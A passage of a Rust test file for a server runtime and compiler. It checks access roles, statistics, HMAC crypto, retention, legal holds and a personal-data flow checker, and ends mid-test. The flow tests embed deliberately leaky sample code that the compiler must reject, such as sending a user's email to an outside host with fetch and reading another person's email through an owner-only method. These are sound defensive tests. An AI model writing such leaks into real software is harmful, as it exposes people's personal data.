    assert_eq!(call_as(&mut rt, 6.0, "Board/main", "add", json!(["x"]), None).unwrap_err().0, Some(400));

    // Explaining runtimes (tj dev) say why.
    let mut dev = server(GUARDED, true);
    assert_eq!(call_as(&mut dev, 1.0, "Board/main", "clear", json!([]), anon()).unwrap_err().1, "not allowed: Board/main.clear needs role staff");
}

#[test]
fn statistics_count_calls_errors_refusals_and_steps() {
    let src = r#"
@server @read("anyone") object Till {
  total: number = 0
  @allow("anyone") pay(n: number) {
    if (n <= 0) { throw new Error("pay something") }
    this.total += n
  }
  @allow("staff") refund() { this.total = 0 }
  @every("1s") check() { }
}
"#;
    let mut rt = server(src, false);
    let anon = || who("", &[]);
    assert!(call_as(&mut rt, 1.0, "Till/a", "pay", json!([5]), anon()).is_ok());
    assert!(call_as(&mut rt, 2.0, "Till/a", "pay", json!([0]), anon()).is_err());
    assert_eq!(call_as(&mut rt, 3.0, "Till/a", "refund", json!([]), anon()).unwrap_err().0, Some(403));
    // Unknown names are refused like any other, but never counted, so requests cannot grow
    // the table.
    assert!(call_as(&mut rt, 4.0, "Till/a", "nope", json!([]), anon()).is_err());
    assert!(call_as(&mut rt, 4.0, "Nope/a", "pay", json!([1]), anon()).is_err());
    rt.handle(1500.0, Input::Tick);

    let s = rt.stats();
    let pay = &s["methods"]["Till.pay"];
    assert_eq!((pay["calls"].clone(), pay["errors"].clone(), pay["refused"].clone()), (json!(2), json!(1), json!(0)));
    assert!(pay["steps"].as_u64().unwrap() > 0, "{s}");
    assert_eq!(s["methods"]["Till.refund"], json!({ "calls": 0, "errors": 0, "refused": 1, "steps": 0 }));
    assert_eq!(s["methods"]["Till.check"]["calls"], json!(1), "timers count too");
    assert_eq!(s["methods"].as_object().unwrap().len(), 3, "{s}");
    assert_eq!((s["objects"].clone(), s["waiting"].clone()), (json!({ "Till": 1 }), json!({})));
    assert_eq!(rt.inspect()["stats"], s, "inspect carries them on every host");

    assert_eq!(rt.method_name("Till/x", "pay").as_deref(), Some("Till.pay"));
    assert_eq!((rt.method_name("Till/x", "nope"), rt.method_name("Nope/x", "pay")), (None, None));
}

#[test]
fn caller_belongs_to_each_call_alarms_and_timers() {
    let mut rt = server(GUARDED, false);
    // Two interleaved async calls from different callers keep their own caller.
    let slow = |rt: &mut Runtime, now: f64, id: &str| {
        let out = rt.handle(now, Input::Call { object: "Board/main".into(), method: "slow".into(), args: vec![], reply: None, call: None, caller: who(id, &[]) });
        out.iter().find_map(|o| if let Output::Effect { id, .. } = o { Some(*id) } else { None }).unwrap()
    };
    let (a, b) = (slow(&mut rt, 1.0, "user:ana"), slow(&mut rt, 1.0, "user:bo"));
    rt.handle(2.0, answered(b, json!({ "status": 200, "headers": {}, "body": "" })));
    rt.handle(3.0, answered(a, json!({ "status": 200, "headers": {}, "body": "" })));
    // An alarm runs as whoever scheduled it; @every timers run as the system.
    call_as(&mut rt, 4.0, "Board/main", "later", json!([10]), who("user:cy", &[])).unwrap();
    rt.handle(1100.0, Input::Tick);
    let s = state(&mut rt, 1200.0, "Board/main");
    assert_eq!(s["by"], json!(["slow:user:bo", "slow:user:ana", "alarm:user:cy"]));
    assert_eq!(s["lastTick"], json!("system"));
}

/// For a server's audit log: calls nobody requested report how they ended (agent tools, run
/// by `invoke`, in the agent test below). Requests do not; the server logs those itself.
#[test]
fn servers_report_timers_and_alarms_as_they_end() {
    let src = r#"
@server @read("anyone") object Desk {
  n: number = 0
  @allow("anyone") bump() { this.n += 1 }
  @allow("signedIn") later(ms: number) { this.schedule(ms, "boom") }
  private boom() { throw new Error("a secret detail") }
  @every("1s") tick() { this.n += 1 }
}
"#;
    let ran = |out: &[Output]| -> Vec<Json> { out.iter().filter(|o| matches!(o, Output::Ran { .. })).map(|o| serde_json::to_value(o).unwrap()).collect() };
    let mut rt = server(src, false);
    let out = rt.handle(1.0, Input::Call { object: "Desk/a".into(), method: "bump".into(), args: vec![], reply: Some(1), call: None, caller: who("user:ana", &[]) });
    assert!(ran(&out).is_empty(), "requests are logged where they arrive");
    call_as(&mut rt, 2.0, "Desk/a", "later", json!([10]), who("user:bo", &[])).unwrap();
    let out = rt.handle(1500.0, Input::Tick);
    assert_eq!(
        ran(&out),
        [
            json!({ "type": "ran", "object": "Desk/a", "method": "boom", "by": "alarm", "caller": "user:bo", "ok": false, "ms": 0 }),
            json!({ "type": "ran", "object": "Desk/a", "method": "tick", "by": "timer", "ok": true, "ms": 0 }),
        ],
        "never error text"
    );

    // Devices keep no audit log.
    let mut device = Runtime::boot(compile(src).unwrap(), Box::new(Shared::default()), Options { render: false, ..Options::new(0.0, 7) }).unwrap().0;
    assert!(ran(&device.handle(1000.0, Input::Tick)).is_empty());
}

#[test]
fn crypto_needs_the_hosts_random_bytes_and_matches_the_standards() {
    // The example from docs/language.md.
    let src = r#"
/// No @read and no @allow: only server code reaches it, and TJ_KEY_FILE encrypts it at rest.
@server object Keys {
  invites: string = ""
  invite(): string {
    if (this.invites === "") { this.invites = crypto.randomId() }
    return this.invites
  }
}

@server @read("staff") object Invites {
  codes: string[] = []
  @allow("staff") create(): string {
    const code = crypto.randomId()
    this.codes.push(crypto.hmac(Keys.get("main").invite(), code))   // only the HMAC is stored
    return code
  }
  @allow("anyone") check(code: string): boolean {
    const mac = crypto.hmac(Keys.get("main").invite(), code)
    return this.codes.some(c => crypto.timingSafeEqual(c, mac))
  }
  @allow("anyone") vector(): string { return crypto.hmac("Jefe", "what do ya want for nothing?") }
}
"#;
    let mut rt = server(src, false);
    let staff = || who("key:ops", &["staff"]);
    let refused = call_as(&mut rt, 1.0, "Invites/i", "create", json!([]), staff()).unwrap_err().1;
    assert!(refused.contains("`entropy` input"), "without the host's bytes, no ids: {refused}");
    assert!(rt.handle(1.0, Input::Entropy { bytes: "ab".into() }).iter().any(|o| matches!(o, Output::Error { .. })), "too few bytes");

    rt.handle(1.0, Input::Entropy { bytes: "07".repeat(32) });
    let code = call_as(&mut rt, 2.0, "Invites/i", "create", json!([]), staff()).unwrap();
    let code = code.as_str().unwrap().to_string();
    assert!(code.len() == 32 && code.bytes().all(|b| b.is_ascii_hexdigit()), "{code}");
    assert_ne!(json!(code), call_as(&mut rt, 2.0, "Invites/i", "create", json!([]), staff()).unwrap());
    assert_eq!(call_as(&mut rt, 3.0, "Invites/i", "check", json!([code]), who("", &[])), Ok(json!(true)));
    assert_eq!(call_as(&mut rt, 3.0, "Invites/i", "check", json!(["0".repeat(32)]), who("", &[])), Ok(json!(false)));
    assert!(!state(&mut rt, 4.0, "Invites/i").to_string().contains(&code), "only HMACs are stored");
    assert_eq!(call_as(&mut rt, 4.0, "Keys/main", "invite", json!([]), staff()).unwrap_err().0, Some(403), "keys stay on the server");
    // RFC 4231, case 2.
    assert_eq!(call_as(&mut rt, 5.0, "Invites/i", "vector", json!([]), who("", &[])), Ok(json!("5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843")));
}

#[test]
fn fetch_warns_once_per_plain_http_origin() {
    let src = r#"
@server @read("anyone") object Feed {
  @allow("anyone") async pull(url: string) { await fetch(url) }
}
"#;
    let mut rt = server(src, false);
    let mut warned = |url: &str| -> Vec<String> {
        let out = rt.handle(1.0, Input::Call { object: "Feed/f".into(), method: "pull".into(), args: vec![json!(url)], reply: None, call: None, caller: who("", &[]) });
        out.into_iter().filter_map(|o| if let Output::Log { level, message } = o { (level == "warn").then_some(message) } else { None }).collect()
    };
    assert_eq!(warned("http://feeds.example.com:8080/a?x=1"), ["fetch uses plain HTTP to feeds.example.com:8080: anyone on the way can read and change it; use https://"]);
    assert!(warned("http://feeds.example.com:8080/b").is_empty(), "once per origin");
    for quiet in ["https://feeds.example.com/a", "http://localhost:4700/x", "http://127.0.0.1/x", "http://[::1]:80/x", "http://10.0.2.2:4700/x"] {
        assert!(warned(quiet).is_empty(), "{quiet}");
    }
}

const ACCOUNTS: &str = r#"
@server @read("owner", "support") object Account {
  @pii("contact", "account") email: string = ""
  @pii("health", "care") notes: string = ""
  plan: string = "free"
  @allow("owner") set(email: string, notes: string) {
    this.email = email
    this.notes = notes
    this.schedule(60000, "remind")
  }
  @allow("owner") async check() { await fetch("https://example.com/verify") }
  private remind() { this.plan = "reminded" }
}
"#;

#[test]
fn personal_data_reaches_its_owner_only() {
    let mut rt = server(ACCOUNTS, false);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["ana@example.com", "allergic to nuts"]), ana()).unwrap();
    let get = |rt: &mut Runtime, caller: Option<Caller>| reply(&rt.handle(2.0, Input::Get { object: "Account/user:ana".into(), reply: Some(1), caller })).unwrap();
    assert_eq!(get(&mut rt, ana()), json!({ "email": "ana@example.com", "notes": "allergic to nuts", "plan": "free" }));
    let masked = json!({ "email": "•••", "notes": "•••", "plan": "free" });
    assert_eq!(get(&mut rt, who("key:desk", &["support"])), masked, "a role that may read sees the rest");
    assert_eq!(get(&mut rt, Some(Caller::trusted())), masked, "tools too");
    let inspected = rt.inspect()["objects"].to_string();
    assert!(inspected.contains("•••") && !inspected.contains("ana@example.com"), "{inspected}");
}

#[test]
fn a_person_can_be_exported_and_erased() {
    let store = Shared::default();
    let boot = || Runtime::boot(compile(ACCOUNTS).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let ana = || who("user:ana", &[]);
    let mut rt = boot();
    call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["ana@example.com", "allergic"]), ana()).unwrap();
    call_as(&mut rt, 1.0, "Account/user:bo", "set", json!(["bo@example.com", ""]), who("user:bo", &[])).unwrap();

    // Export: everything held about one person, unmasked, from memory or the store.
    let mut fresh = boot();
    assert_eq!(fresh.export_subject("user:ana").unwrap(), json!({ "Account/user:ana": { "email": "ana@example.com", "notes": "allergic", "plan": "free" } }));
    assert_eq!(fresh.export_subject("user:nobody").unwrap(), json!({}));

    // Not while a call is part way through the object.
    let pending = rt.handle(2.0, Input::Call { object: "Account/user:ana".into(), method: "check".into(), args: vec![], reply: Some(5), call: None, caller: ana() });
    let effect = pending.iter().find_map(|o| if let Output::Effect { id, .. } = o { Some(*id) } else { None }).unwrap();
    assert_eq!(rt.erase_subject("user:ana", None).err().map(|e| e.0), Some(409));
    rt.handle(3.0, answered(effect, json!({ "status": 200, "headers": {}, "body": "" })));

    // Erase: back to the defaults, alarms gone, and replicas hear of it as a deletion.
    let e = rt.erase_subject("user:ana", None).unwrap();
    let (erased, out) = (e.erased, e.outputs);
    assert_eq!(erased, ["Account/user:ana"]);
    let change = out.iter().find_map(|o| if let Output::Changed { object, state, seq } = o { Some((object.clone(), state.clone(), *seq)) } else { None }).expect("replicas hear of it");
    assert_eq!((change.0.as_str(), &change.1), ("Account/user:ana", &Json::Null));
    let stored = store.0.borrow().data.get("Account/user:ana").cloned().unwrap();
    assert!(!stored.contains("ana@example.com") && !stored.contains("\"alarms\":[{"), "{stored}");
    assert_eq!(boot().export_subject("user:ana").unwrap()["Account/user:ana"]["email"], json!(""), "after a restart too");
    assert_eq!(boot().export_subject("user:bo").unwrap()["Account/user:bo"]["email"], json!("bo@example.com"), "nobody else");
    // A device that reconnects later resumes after its change number and gets the blank.
    assert!(rt.changed_unless(&["Account/user:ana".into()], |_, seq| seq < change.2).len() == 1);
}

#[test]
fn a_failed_erasure_erases_nothing() {
    let store = Flaky::default();
    let mut rt = Runtime::boot(compile(ACCOUNTS).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1.0, "Account/user:ana", "set", json!(["ana@example.com", ""]), who("user:ana", &[])).unwrap();
    store.1.set(true);
    assert_eq!(rt.erase_subject("user:ana", None).err().map(|e| e.0), Some(503));
    store.1.set(false);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Account/user:ana"]["email"], json!("ana@example.com"), "and says so, rather than claiming it worked");
    rt.handle(61_000.0, Input::Tick);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Account/user:ana"]["plan"], json!("reminded"), "its alarms still run");
}

/// A server runs every object on one thread, so a runaway call is stopped sooner there
/// (about 0.3 s), and the server answers the next call as usual.
#[test]
fn a_runaway_call_on_a_server_fails_and_the_server_carries_on() {
    let src = r#"
@server @read("anyone") object Spin {
  n: number = 0
  @allow("anyone") forever() { while (true) { this.n += 1 } }
  @allow("anyone") ok(): string { return "alive" }
}
"#;
    let mut rt = server(src, false);
    let err = call_as(&mut rt, 1.0, "Spin/s", "forever", json!([]), who("", &[])).unwrap_err().1;
    assert!(err.contains("ran too long"), "{err}");
    let steps = rt.stats()["methods"]["Spin.forever"]["steps"].as_u64().unwrap();
    assert!((20_000_000..20_000_100).contains(&steps), "{steps}");
    assert_eq!(call_as(&mut rt, 2.0, "Spin/s", "ok", json!([]), who("", &[])), Ok(json!("alive")));
    // Failed calls roll back uncommitted mutations atomically (atomic turns).
    assert_eq!(state(&mut rt, 3.0, "Spin/s")["n"].as_u64().unwrap(), 0);
}

/// The account object the flow tests build on.
const PII_ACCOUNT: &str = r#"
@server @read("owner", "support") object Account {
  @pii("contact", "account", "billing") email: string = ""
  @pii("health", "care") notes: string = ""
  @pii("contact", "account") phones: string[] = []
  plan: string = "free"
  label: string = ""
"#;

/// Compiles PII_ACCOUNT plus `members` (inside Account) and `rest` (after it); the errors.
fn flow(members: &str, rest: &str) -> String {
    let src = format!("{PII_ACCOUNT}{members}\n}}\n{rest}");
    compile(&src).err().map(|e| e.iter().map(|d| format!("{} | {}", d.message, d.hint.clone().unwrap_or_default())).collect::<Vec<_>>().join("\n")).unwrap_or_default()
}

#[test]
fn personal_data_cannot_leave_without_a_purpose() {
    // The plain sinks.
    let leaks = [
        (r#"@allow("owner") async send() { await fetch("https://x.example/?e=" + this.email) }"#, "reaches `fetch`"),
        (r#"@allow("owner") tell() { this.emit("changed", { e: this.email }) }"#, "reaches `emit`"),
        (r#"@allow("owner") fail() { throw new Error(`bad ${this.email}`) }"#, "reaches an error message"),
        (r#"@allow("owner") log() { console.log(this.notes) }"#, "reaches the log"),
        (r#"@allow("owner") copy() { this.label = this.email }"#, "reaches `this.label`, which is not marked as personal data"),
        (r#"@allow("owner") later() { this.schedule(1000, "ping", this.email) }
  private ping(e: string) { }"#, "reaches an alarm's arguments"),
        (r#"@allow("anyone") show(): string { return this.email }"#, "is returned here to callers who do not own it"),
        (r#"@allow("owner", "support") whole(): string { return JSON.stringify(this) }"#, "is returned here"),
    ];
    for (code, want) in leaks {
        let e = flow(code, "");
        assert!(e.contains(want), "{code}\n=> {e}");
        assert!(e.contains("with the purpose it is sent for (account, billing)") || e.contains("reveal(value, \"care\")") || e.contains("different purposes"), "{e}");
    }

    // critic-reply-006 L1: someone else's data through an owner-only method.
    let e = flow(r#"@allow("owner") peek(victim: string): string { return Account.get(victim).email }"#, "");
    assert!(e.contains("may be about someone other than the caller"), "{e}");
    let e = flow(r#"@allow("owner") steal(victim: string) { this.email = Account.get(victim).email }"#, "");
    assert!(e.contains("may be about someone other than the owner of the object it is written into (`this.email`)"), "{e}");
    // L2: through a container filled in another function.
    let e = flow(r#"@allow("owner") run() {
    const box: string[] = []
    collect(box, this)
    this.emit("ev", box)
  }"#, "function collect(out: string[], a: Account) { out.push(a.email) }");
    assert!(e.contains("reaches `emit`"), "{e}");
    // L3: a module-level variable.
    let e = flow(r#"@allow("owner") keep() { stash = this.email }"#, "let stash: string = \"\"");
    assert!(e.contains("the module-level variable `stash`"), "{e}");
    let e = flow(r#"@allow("owner") keep() { box.push(this.email) }"#, "const box: string[] = []");
    assert!(e.contains("the module-level variable `box`"), "{e}");
    // L4: the whole object, and a tool that hands it to the AI model.
    let e = flow(r#"@allow("owner") all() { this.emit("x", `${this}`) }"#, "");
    assert!(e.contains("the whole Account object"), "{e}");
    let e = flow(r#"@allow("owner") myEmail(): string { return this.email }"#, r#"
const tools = [{ name: "email", object: "Account/me", method: "myEmail", description: "", params: [], input: {}, fixed: {} }]"#);
    assert!(e.contains("the tool Account.myEmail returns") && e.contains("AI model"), "{e}");
    for object in ["`Account/${caller.id}`", "\"Account/\" + caller.id"] {
        let tools = format!("function tools() {{ return [{{ name: \"email\", object: {object}, method: \"myEmail\", description: \"\", params: [], input: {{}}, fixed: {{}} }}] }}");
        let e = flow(r#"@allow("owner") myEmail(): string { return this.email }"#, &tools);
        assert!(e.contains("the tool Account.myEmail returns"), "{object}: {e}");
    }

    // critic-008: a nested function and a callback see the outer variables.
    let e = flow(r#"@allow("anyone") leak(id: string): string {
    const e = Account.get(id).email
    function read(): string { return e }
    return read()
  }"#, "");
    assert!(e.contains("is returned here to callers who do not own it"), "{e}");
    let e = flow(r#"@allow("owner") leak() {
    let out = ""
    ;[1].forEach(x => { out = this.email })
    this.emit("ev", out)
  }"#, "");
    assert!(e.contains("reaches `emit`"), "{e}");
    // Into another object, directly or through a variable.
    let room = r#"@server @read("anyone") object Room { messages: string[] = [] }"#;
    let e = flow(r#"@allow("owner") post() { Room.get("lobby").messages.push(this.email) }"#, room);
    assert!(e.contains("reaches `Room.messages`, which is not marked as personal data"), "{e}");
    let e = flow(r#"@allow("owner") post() {
    const r = Room.get("lobby")
    r.messages.push(this.email)
  }"#, room);
    assert!(e.contains("reaches `Room.messages`"), "{e}");
    // A tool whose object it cannot read is reported, not skipped.
    let e = flow(r#"@allow("owner") myEmail(): string { return this.email }"#, r#"
function tools(o: string) { return [{ name: "email", object: o, method: "myEmail", description: "", params: [], input: {}, fixed: {} }] }"#);
    assert!(e.contains("cannot follow this tool's object"), "{e}");

    // What tj:privacy exports is all of a person's data: theirs to them, nobody else's.
    let export = "import { exportData } from \"tj:privacy\"\n";
    let e = flow(r#"@allow("owner") async mine(): any { return await exportData(caller.id) }"#, export);
    assert_eq!(e, "", "a person's own data, to them");
    let e = flow(r#"@allow("owner") async mine(): any { return await exportData(this.id) }"#, export);
    assert_eq!(e, "", "this.id is the owner's id in an owner-only method");
    let e = flow(r#"@allow("support") async look(id: string): any { return await exportData(id) }"#, export);
    assert!(e.contains("exportData(...)") && e.contains("is returned here to callers who do not own it"), "{e}");

    // A list from Class.all() may be anyone's: personal fields from it are other people's,
    // the rest are not personal at all.
    let e = flow(r#"@allow("signedIn") everyone(): string[] { return Account.all().map(a => a.email) }"#, "");
    assert!(e.contains("is returned here to callers who do not own it"), "{e}");
    let e = flow(r#"@allow("signedIn") plans(): string[] { return Account.all().filter(a => a.plan !== "").map(a => a.plan) }"#, "");
    assert_eq!(e, "", "plain fields of anyone's objects are not personal data");
    // reduce's callback takes the accumulator first: the element is still anyone's object.
    let e = flow(r#"@allow("signedIn") joined(): string { return Account.all().reduce((acc, a) => acc + a.email, "") }"#, "");
    assert!(e.contains("is returned here to callers who do not own it"), "{e}");
    let e = flow(r#"@allow("signedIn") both(): any { return Account.all().concat(Account.all().map(a => a.email)) }"#, "");
    assert!(e.contains("is returned here"), "concat's argument is checked: {e}");

    // Purposes are enforced, and mixing fields for different purposes is refused.
    assert_eq!(flow(r#"@allow("owner") async bill() { await fetch("https://pay.example/?e=" + reveal(this.email, "billing")) }"#, ""), "");
    let e = flow(r#"@allow("owner") async ad() { await fetch("https://ads.example/?e=" + reveal(this.email, "ads")) }"#, "");
    assert!(e.contains("\"ads\" is not a purpose of this personal data: Account.email is for account, billing"), "{e}");
    let e = flow(r#"@allow("owner") async both() { await fetch(reveal(`${this.email} ${this.notes}`, "account")) }"#, "");
    assert!(e.contains("different purposes"), "{e}");
}

#[test]
fn correct_code_with_personal_data_compiles() {
    let ok = [
        // F1: a helper that only reads what is not personal.
        (r#"@allow("support") canUpgrade(id: string): boolean { return !isPaid(Account.get(id)) }"#, "function isPaid(a: Account): boolean { return a.plan !== \"free\" }"),
        // F2: array callbacks over personal data, kept in a personal field.
        (r#"@allow("owner") removePhone(p: string) { this.phones = this.phones.filter(x => x !== p) }"#, ""),
        // F3: whether a field is filled in, and errors that do not contain it.
        (r#"@allow("owner") ensure() { if (this.email === "") { throw new Error("please add an email") } }
  @allow("owner", "support") hasEmail(): boolean { return this.email !== "" }"#, ""),
        // F4: the owner's own data back to the owner, and on screen.
        (r#"@allow("owner") mine(): string { return this.email }
  @allow("owner") setEmail(e: string) { this.email = e.trim() }"#, r#"
const me = Account.get("me")
export function App() { return <Column><Text>{me.email}</Text></Column> }"#),
        // Reading through the caller's own id in an owner-only method.
        (r#"@allow("owner") echo(): string { return Account.get(caller.id).email }"#, ""),
    ];
    for (members, rest) in ok {
        assert_eq!(flow(members, rest), "", "{members}");
    }
    // Apps without personal data are not checked at all.
    assert!(compile("object A { n: number = 0\n  f() { console.log(this.n) } }").is_ok());
}

/// Only an object's own methods change its fields, containers included: from outside, they
/// are read-only views (critic-008, builder-reply-007-008).
#[test]
fn other_objects_fields_are_read_only_from_outside() {
    let src = r#"
type Msg = { text: string }
@server @read("anyone") object Room {
  messages: Msg[] = [{ text: "hello" }]
  meta: { tags: string[] } = { tags: [] }
  @allow("anyone") post(text: string) { this.messages.push({ text: text }) }
  list(): Msg[] { return this.messages }
  fresh(): Msg[] { return this.messages.filter(m => m.text !== "") }
  first(): Msg { return this.messages[0] }
  wrapped(): { list: Msg[] } { return { list: this.messages } }
  looped(): any {
    const w: any = { list: this.messages }
    w.self = w
    return w
  }
}
@server @read("anyone") object Poster {
  @allow("anyone") direct() { Room.get("lobby").messages.push({ text: "x" }) }
  @allow("anyone") alias() { const m = Room.get("lobby").messages; m.push({ text: "x" }) }
  @allow("anyone") nested() { Room.get("lobby").meta.tags.push("x") }
  @allow("anyone") element() { Room.get("lobby").messages[0].text = "changed" }
  @allow("anyone") returned() { Room.get("lobby").list().push({ text: "x" }) }
  @allow("anyone") firstOne() { Room.get("lobby").first().text = "changed" }
  @allow("anyone") wrapper(): number {
    const w = Room.get("lobby").wrapped()
    w.list.push({ text: "x" })
    return 0
  }
  @allow("anyone") looped() { Room.get("lobby").looped().self.list.push({ text: "x" }) }
  @allow("anyone") values() { Object.values(Room.get("lobby").meta)[0].push("x") }
  @allow("anyone") entries() { Object.entries(Room.get("lobby").meta)[0][1].push("x") }
  @allow("anyone") sorted() { Room.get("lobby").meta.tags.sort((a, b) => 0) }
  @allow("anyone") newWrapper(): number {
    const w = Room.get("lobby").wrapped()
    w.list = []
    return w.list.length + 1
  }
  @allow("anyone") copy(): number {
    const c = Room.get("lobby").messages.slice()
    c.push({ text: "mine" })
    return c.length
  }
  @allow("anyone") copyInside() { const c = [...Room.get("lobby").messages]; c[0].text = "changed" }
  @allow("anyone") freshResult(): number {
    const f = Room.get("lobby").fresh()
    f.push({ text: "mine" })
    return f.length
  }
}
"#;
    let mut rt = server(src, false);
    let anyone = || who("", &[]);
    for method in ["direct", "alias", "nested", "element", "returned", "copyInside", "firstOne", "wrapper", "looped", "values", "entries", "sorted"] {
        let err = call_as(&mut rt, 1.0, "Poster/p", method, json!([]), anyone()).unwrap_err().1;
        assert!(err.contains("only that object's own methods can change it"), "{method}: {err}");
    }
    assert_eq!(call_as(&mut rt, 2.0, "Poster/p", "copy", json!([]), anyone()), Ok(json!(2)), "a copy is the caller's");
    assert_eq!(call_as(&mut rt, 2.0, "Poster/p", "freshResult", json!([]), anyone()), Ok(json!(2)), "so is a new array a method returns");
    assert_eq!(call_as(&mut rt, 2.0, "Poster/p", "newWrapper", json!([]), anyone()), Ok(json!(1)), "and a new record around Room's data");
    call_as(&mut rt, 3.0, "Room/lobby", "post", json!(["hi"]), anyone()).unwrap();
    let room = state(&mut rt, 4.0, "Room/lobby");
    assert_eq!(room["messages"], json!([{ "text": "hello" }, { "text": "hi" }]), "only Room's own method changed it");
    assert_eq!(room["meta"], json!({ "tags": [] }));
}

const DAY: f64 = 86_400_000.0;

const KEPT: &str = r#"
@server @read("owner") @retain("1d") object Visit {
  @pii("location", "service") place: string = ""
  @allow("owner") set(p: string) { this.place = p }
  @allow("owner") async check() { await fetch("https://maps.example.com/") }
}
@server @read("owner") @retain("1d", "created") object Signup {
  note: string = ""
  @allow("owner") set(n: string) { this.note = n }
}
@server @read("owner") @legalHold("30d") object Invoice {
  @pii("financial", "billing") amount: number = 0
  @allow("owner") bill(n: number) { this.amount = n }
}
@server @read("owner") object Account {
  @pii("contact", "account") email: string = ""
  @allow("owner") set(e: string) { this.email = e }
}
@server @read("anyone") object Board {
  pings: number = 0
  @allow("signedIn") later() { this.schedule(5 * 86400000, "ping") }
  private ping() { this.pings += 1 }
}
"#;

fn kept(store: &Shared, now: f64) -> Runtime {
    Runtime::boot(compile(KEPT).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0
}

fn erased_outputs(out: &[Output]) -> Vec<(String, String)> {
    out.iter().filter_map(|o| if let Output::Erased { object, reason, .. } = o { Some((object.clone(), reason.clone())) } else { None }).collect()
}

#[test]
fn retention_erases_on_time_and_never_twice() {
    let store = Shared::default();
    let mut rt = kept(&store, 0.0);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1000.0, "Visit/user:ana", "set", json!(["Riyadh"]), ana()).unwrap();
    call_as(&mut rt, 1000.0, "Signup/user:ana", "set", json!(["a"]), ana()).unwrap();
    // "changed" counts from the last change; "created" does not move.
    call_as(&mut rt, 0.8 * DAY, "Visit/user:ana", "set", json!(["Jeddah"]), ana()).unwrap();
    call_as(&mut rt, 0.8 * DAY, "Signup/user:ana", "set", json!(["b"]), ana()).unwrap();
    let out = rt.handle(1.2 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Signup/user:ana".into(), "retain".into())]);
    let out = rt.handle(1.9 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Visit/user:ana".into(), "retain".into())]);
    // Someone who comes back starts a fresh clock, even when it counts from creation.
    call_as(&mut rt, 3.5 * DAY, "Signup/user:ana", "set", json!(["back"]), ana()).unwrap();
    assert!(erased_outputs(&rt.handle(4.0 * DAY, Input::Tick)).is_empty(), "not erased the day after coming back");
    assert_eq!(erased_outputs(&rt.handle(4.6 * DAY, Input::Tick)), [("Signup/user:ana".into(), "retain".into())]);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Visit/user:ana"]["place"], json!(""));
    // A blank object is not erased again every hour.
    for hour in 1..30 {
        assert!(erased_outputs(&rt.handle(1.9 * DAY + f64::from(hour) * 3_600_000.0, Input::Tick)).is_empty());
    }
}

#[test]
fn retention_reads_records_without_loading_them_and_dates_old_ones() {
    let store = Shared::default();
    call_as(&mut kept(&store, 0.0), 1000.0, "Visit/user:bo", "set", json!(["Dammam"]), who("user:bo", &[])).unwrap();
    // A record from before times were kept counts from when it is first seen.
    store.0.borrow_mut().data.insert("Visit/user:old".into(), r#"{"state":{"place":"Abha"},"seq":1}"#.into());

    let mut rt = kept(&store, 2.0 * DAY);
    let out = rt.handle(2.0 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Visit/user:bo".into(), "retain".into())]);
    assert!(rt.inspect()["objects"].as_array().unwrap().is_empty(), "nothing was loaded into memory");
    let bo: Json = serde_json::from_str(&store.0.borrow().data["Visit/user:bo"]).unwrap();
    assert_eq!(bo["state"], json!({ "place": "" }));
    let old: Json = serde_json::from_str(&store.0.borrow().data["Visit/user:old"]).unwrap();
    assert_eq!((old["state"]["place"].clone(), old["created"].as_f64()), (json!("Abha"), Some(2.0 * DAY)), "dated, not erased");
    let out = rt.handle(3.1 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Visit/user:old".into(), "retain".into())]);
}

#[test]
fn retention_waits_for_a_call_part_way_through_and_an_erase_typo_spares_shared_objects() {
    let store = Shared::default();
    let mut rt = kept(&store, 0.0);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1000.0, "Visit/user:ana", "set", json!(["Riyadh"]), ana()).unwrap();
    let out = rt.handle(2000.0, Input::Call { object: "Visit/user:ana".into(), method: "check".into(), args: vec![], reply: Some(9), call: None, caller: ana() });
    let effect = fetches(&out)[0];
    assert!(erased_outputs(&rt.handle(1.5 * DAY, Input::Tick)).is_empty(), "not while a call is part way through");
    rt.handle(1.5 * DAY, answered(effect, json!({ "status": 200, "headers": {}, "body": "" })));
    assert_eq!(erased_outputs(&rt.handle(1.5 * DAY + 3_600_000.0, Input::Tick)), [("Visit/user:ana".into(), "retain".into())]);

    // `tj privacy erase main` by mistake: Board/main belongs to nobody, so it is untouched.
    call_as(&mut rt, 2.0 * DAY, "Board/main", "later", json!([]), ana()).unwrap();
    assert!(rt.erase_subject("main", None).unwrap().erased.is_empty());
}

#[test]
fn retention_works_in_batches_so_the_server_keeps_answering() {
    let store = Shared::default();
    for i in 0..1100 {
        store.0.borrow_mut().data.insert(format!("Visit/user:{i}"), r#"{"state":{"place":"x"},"seq":1,"created":1000,"changed":1000}"#.into());
    }
    let mut rt = kept(&store, 2.0 * DAY);
    let mut per_tick = Vec::new();
    for step in 0..4 {
        per_tick.push(erased_outputs(&rt.handle(2.0 * DAY + f64::from(step), Input::Tick)).len());
    }
    assert_eq!(per_tick, [500, 500, 100, 0]);
}

#[test]
fn a_legal_hold_keeps_records_until_it_ends_then_the_erasure_happens() {
    let store = Shared::default();
    let mut rt = kept(&store, 0.0);
    let ana = || who("user:ana", &[]);
    call_as(&mut rt, 1000.0, "Invoice/user:ana", "bill", json!([120]), ana()).unwrap();
    call_as(&mut rt, 1000.0, "Account/user:ana", "set", json!(["ana@example.com"]), ana()).unwrap();
    let e = rt.erase_subject("user:ana", None).unwrap();
    assert_eq!(e.erased, ["Account/user:ana"]);
    assert_eq!(e.held, [("Invoice/user:ana".to_string(), 1000.0 + 30.0 * DAY)]);
    assert_eq!(rt.export_subject("user:ana").unwrap()["Invoice/user:ana"]["amount"], json!(120), "kept while held");

